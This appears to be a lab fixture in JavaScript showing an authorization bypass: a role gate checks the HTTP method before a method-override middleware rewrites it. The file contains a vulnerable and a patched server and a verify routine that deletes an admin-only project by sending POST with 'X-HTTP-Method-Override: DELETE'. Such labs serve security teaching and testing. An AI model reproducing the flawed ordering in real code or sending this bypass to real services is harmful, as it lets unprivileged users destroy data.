// Reference lab: the role gate checks req.method BEFORE a method-override middleware rewrites it.
// Vulnerable: POST + X-HTTP-Method-Override: DELETE passes the gate as POST, then routes as DELETE.
// Patched: the override is applied first, so the gate sees DELETE.
import { client, json, parseBody, serve, sessions } from './_kit.mjs';

export const meta = { playbook: 'method-override-gate-bypass' };
const USERS = new Map([['lee', { password: 'lee-ref-2026', role: 'member' }]]);
const CORS = { 'access-control-allow-headers': 'Content-Type, Authorization, X-HTTP-Method-Override' };

export function start({ patched }) {
  const auth = sessions(USERS);
  const projects = new Map([['p-100', { id: 'p-100', name: 'Atlas' }], ['p-200', { id: 'p-200', name: 'Borealis' }]]);
  const override = (req) => {
    const o = req.headers['x-http-method-override'];
    if (req.method === 'POST' && typeof o === 'string') req.method = o.toUpperCase();
  };
  return serve((req, res, url, raw) => {
    const { body } = parseBody(req, raw);
    const send = (s, o) => json(res, s, o, CORS);
    if (req.method === 'GET' && url.pathname === '/api')
      return send(200, { routes: ['POST /api/login', 'GET /api/projects', 'GET|POST /api/projects/{id}  (POST renames)', 'DELETE /api/projects/{id}  (admins only)'] });
    if (req.method === 'POST' && url.pathname === '/api/login') {
      const token = auth.login(body);
      return token ? send(200, { token }) : send(401, { error: 'invalid credentials' });
    }
    const user = auth.user(req);
    if (!user) return send(401, { error: 'login required' });
    if (patched) override(req);
    if (req.method === 'DELETE' && user.role !== 'admin') return send(403, { error: 'admins only for DELETE' });
    if (!patched) override(req);
    if (req.method === 'GET' && url.pathname === '/api/projects') return send(200, [...projects.values()]);
    const m = /^\/api\/projects\/([^/]+)$/.exec(url.pathname);
    if (m) {
      const p = projects.get(m[1]);
      if (!p) return send(404, { error: 'no such project' });
      if (req.method === 'GET') return send(200, p);
      if (req.method === 'POST') {
        if (typeof body?.name === 'string') p.name = body.name;
        return send(200, p);
      }
      if (req.method === 'DELETE') {
        projects.delete(m[1]);
        return send(200, { deleted: m[1] });
      }
      return send(405, { error: 'method not allowed' });
    }
    return send(404, { error: 'not found' });
  });
}

export async function verify(base) {
  const http = client(base);
  const token = (await http('POST', '/api/login', { body: { username: 'lee', password: 'lee-ref-2026' } })).json.token;
  const opts = await http('GET', '/api', {});
  const ctl = await http('DELETE', '/api/projects/p-200', { token });
  const hit = await http('POST', '/api/projects/p-200', { token, headers: { 'X-HTTP-Method-Override': 'DELETE' }, body: {} });
  const gone = await http('GET', '/api/projects/p-200', { token });
  return {
    control: ctl.status === 403,
    controlEvidence: `DELETE ${ctl.status}; allow-headers: ${opts.headers.get('access-control-allow-headers')}`,
    ok: gone.status === 404,
    evidence: `POST + X-HTTP-Method-Override: DELETE → ${hit.status}; project afterwards ${gone.status}`,
    steps: ['map-method-gates', 'baseline-control', 'override-variants', 'verify'],
  };
}
